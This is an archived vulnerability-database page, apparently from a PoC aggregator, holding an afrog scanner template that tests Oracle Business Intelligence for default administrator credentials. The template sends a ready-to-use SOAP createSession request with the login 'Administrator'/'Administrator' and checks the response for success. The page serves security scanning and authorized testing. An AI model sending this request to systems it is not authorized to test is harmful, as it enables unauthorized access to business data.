---
title: 'oracle-business-intelligence-password: Oracle Business Intelligence Default Login'
cve: ''
severity: 高危
type: ''
vendor: oracle
product: Oracle Business Intelligence
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/oracle-business-intelligence-password.yaml
biupoc_url: https://poc.biu.life/ti/ala-j12VL1aMr_8Qz5nLPkRqoDwMrrcTPWYSHVry6UsWQJpGI6BIkaVgrXsPVELWo3K4Sd1WwKMg1t6O3ZiD7n-h3KXjbTTFN0cdGY3GeyjWMvYKE1E4KA
references:
- https://forums.oracle.com/ords/apexds/post/default-administrator-password-in-bi-administration-tool-se-0255
- https://forums.oracle.com/ords/apexds/post/business-analytics-default-username-password-6494
- https://docs.oracle.com/en/middleware/bi/analytics-server/administer-publisher-oas/manage-bi-system-user-credentials.html
- https://docs.oracle.com/en/middleware/bi/analytics-server/security-oas/reset-bi-system-user-credential.html
- https://www.acunetix.com/vulnerabilities/web/oracle-business-intelligence-default-administrative-credentials/
- https://dba.stackexchange.com/questions/143047/what-is-the-default-username-and-password-to-the-oracle-pre-built-virtual-machin
- https://docs.oracle.com/cd/E12096_01/books/AnyDeploy/AnyDeployMisc2.html
- https://forums.oracle.com/ords/apexds/post/obiee-11g-resetting-or-finding-out-password-for-analytics-1790
- https://docs.oracle.com/middleware/12211/biee/BIESC/GUID-318425C8-720F-44C3-9C37-579A1AC167CB.htm
---

# oracle-business-intelligence-password: Oracle Business Intelligence Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ala-j12VL1aMr_8Qz5nLPkRqoDwMrrcTPWYSHVry6UsWQJpGI6BIkaVgrXsPVELWo3K4Sd1WwKMg1t6O3ZiD7n-h3KXjbTTFN0cdGY3GeyjWMvYKE1E4KA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Oracle Business Intelligence
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Oracle Business Intelligence default admin credentials were discovered.

## PoC

```yaml
id: oracle-business-intelligence-password

info:
  name: Oracle Business Intelligence Default Login
  author: milo2012
  severity: high
  verified: false
  description: |-
    Oracle Business Intelligence default admin credentials were discovered.
  reference:
    - https://docs.oracle.com/cd/E12096_01/books/AnyDeploy/AnyDeployMisc2.html
  tags: oracle,business-intelligence,default-login
  created: 2023/07/24

rules:
  r0:
    request:
      method: POST
      path: /xmlpserver/services/XMLPService
      headers:
        Content-Type: text/xml
        SOAPAction: ""
      body: |
        <soapenv:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:rep="http://xmlns.oracle.com/oxp/service/report">
           <soapenv:Header/>
           <soapenv:Body>
              <rep:createSession soapenv:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
                 <username xsi:type="xsd:string">Administrator</username>
                 <password xsi:type="xsd:string">Administrator</password>
                 <domain xsi:type="xsd:string">bi</domain>
              </rep:createSession>
           </soapenv:Body>
        </soapenv:Envelope>
    expression: response.status == 200 && response.body.bcontains(b'createSessionReturn')
expression: r0()
```

独立文件：[`pocs/2025/2025_oracle-business-intelligence-password-oracle-business-intelligence-default-login.yaml`](../../pocs/2025/2025_oracle-business-intelligence-password-oracle-business-intelligence-default-login.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/oracle-business-intelligence-password.yaml
- https://forums.oracle.com/ords/apexds/post/default-administrator-password-in-bi-administration-tool-se-0255
- https://forums.oracle.com/ords/apexds/post/business-analytics-default-username-password-6494
- https://docs.oracle.com/en/middleware/bi/analytics-server/administer-publisher-oas/manage-bi-system-user-credentials.html
- https://docs.oracle.com/en/middleware/bi/analytics-server/security-oas/reset-bi-system-user-credential.html
- https://www.acunetix.com/vulnerabilities/web/oracle-business-intelligence-default-administrative-credentials/
- https://dba.stackexchange.com/questions/143047/what-is-the-default-username-and-password-to-the-oracle-pre-built-virtual-machin
- https://docs.oracle.com/cd/E12096_01/books/AnyDeploy/AnyDeployMisc2.html
- https://forums.oracle.com/ords/apexds/post/obiee-11g-resetting-or-finding-out-password-for-analytics-1790
- https://docs.oracle.com/middleware/12211/biee/BIESC/GUID-318425C8-720F-44C3-9C37-579A1AC167CB.htm
